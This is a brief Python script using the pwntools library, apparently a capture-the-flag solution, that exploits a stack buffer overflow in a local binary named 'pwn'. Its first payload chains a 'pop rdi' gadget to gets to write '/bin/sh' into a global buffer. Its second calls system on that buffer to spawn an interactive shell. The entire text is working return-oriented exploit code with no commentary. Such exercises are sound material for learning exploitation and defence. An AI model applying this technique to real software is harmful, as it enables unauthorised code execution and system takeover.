from pwn import *
p = process('./pwn')
elf = ELF('./pwn')
offset = 18
system_plt = elf.plt['system']
gets_plt = elf.plt['gets']
main_addr = elf.symbols['main']
buf2_addr = elf.symbols['buf2']

pop_rdi = 0x00000000004007f3
ret = 0x00000000004004fe

payload1 = b'a' * offset + p64(pop_rdi) + p64(buf2_addr) + p64(gets_plt) + p64(main_addr)
p.sendline(payload1)
p.sendline(b'/bin/sh')

payload2 = b'a' * offset + p64(ret) + p64(pop_rdi) + p64(buf2_addr) + p64(system_plt)
p.sendline(payload2)
p.interactive()

